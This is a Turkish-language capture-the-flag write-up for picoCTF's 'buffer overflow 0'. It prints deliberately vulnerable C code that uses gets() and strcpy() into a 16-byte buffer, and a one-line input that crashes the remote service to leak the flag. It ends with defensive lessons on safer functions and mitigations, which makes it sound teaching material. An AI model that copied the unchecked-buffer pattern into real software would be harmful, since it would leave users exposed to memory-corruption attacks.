# buffer overflow 0

| | |
|---|---|
| Platform | picoCTF / CyLab Security Academy |
| Kategori | Binary Exploitation |
| Zorluk | Kolay |
| Araçlar | `wget`, `cat`, `nc` |

## Görev
Bir C programı ve kaynak kodu (`vuln.c`) veriliyor. Program uzaktaki bir sunucuda çalışıyor; amaç programı çökertip flag'i almak.

## 1. Kaynak kodu okumak
```bash
wget <vuln.c bağlantısı>
cat vuln.c
```
Koddaki önemli kısımlar (sadeleştirilmiş):
```c
void sigsegv_handler(int sig) {
    printf("%s\n", flag);           // program çökerse flag'i yazdırır!
    exit(1);
}

void vuln(char *input) {
    char buf2[16];                   // sadece 16 baytlık yer
    strcpy(buf2, input);             // uzunluk kontrolü YOK
}

int main() {
    signal(SIGSEGV, sigsegv_handler);   // çökme olursa handler'ı çağır
    char buf1[100];
    gets(buf1);                      // kullanıcıdan sınırsız girdi alır
    vuln(buf1);
}
```

## 2. Açığı bulmak
- `gets()` ve `strcpy()` gelen verinin **uzunluğunu kontrol etmez**.
- `buf2` sadece 16 bayt. Daha uzun bir girdi verilirse fazlası bellekte `buf2`'nin arkasındaki alanların üzerine yazılır: **buffer overflow**.
- Yeterince uzun girdi, fonksiyonun dönüş adresini bozar ve program **segmentation fault (SIGSEGV)** ile çöker.
- Program çökünce `sigsegv_handler` çalışır ve **flag'i ekrana basar**.

Yani yapılacak tek şey: programı çökertecek kadar uzun bir girdi vermek.

## 3. İstismar
```bash
nc <sunucu> <port>
```
`Input:` sorusuna 16 bayttan çok daha uzun bir şey yazdım (ör. 50 tane `A`). Program çöktü ve flag ekrana geldi.

Python ile uzun girdi üretmek:
```bash
python3 -c "print('A' * 50)" | nc <sunucu> <port>
```

**Flag:** `picoCTF{...}` (paylaşılmıyor)

## Öğrendiklerim
- **Buffer overflow:** Ayrılan alandan fazla veri yazınca bellekteki komşu alanlar bozulur.
- **Tehlikeli C fonksiyonları:** `gets`, `strcpy`, `strcat`, `sprintf` uzunluk kontrol etmez. Güvenli alternatifleri: `fgets`, `strncpy`, `snprintf`.
- **Segmentation fault:** Program erişmemesi gereken belleğe dokununca işletim sistemi onu durdurur.
- **Kaynak kodu okumak**, istismarın yarısıdır: açık çoğu zaman tek bir satırdadır.

> 💼 Mülakat sorusu: "Buffer overflow nedir, nasıl önlenir?" → Girdi uzunluğu kontrol edilmeden sabit boyutlu bir alana yazılması. Önlemler: güvenli fonksiyonlar, stack canary, ASLR, NX/DEP.
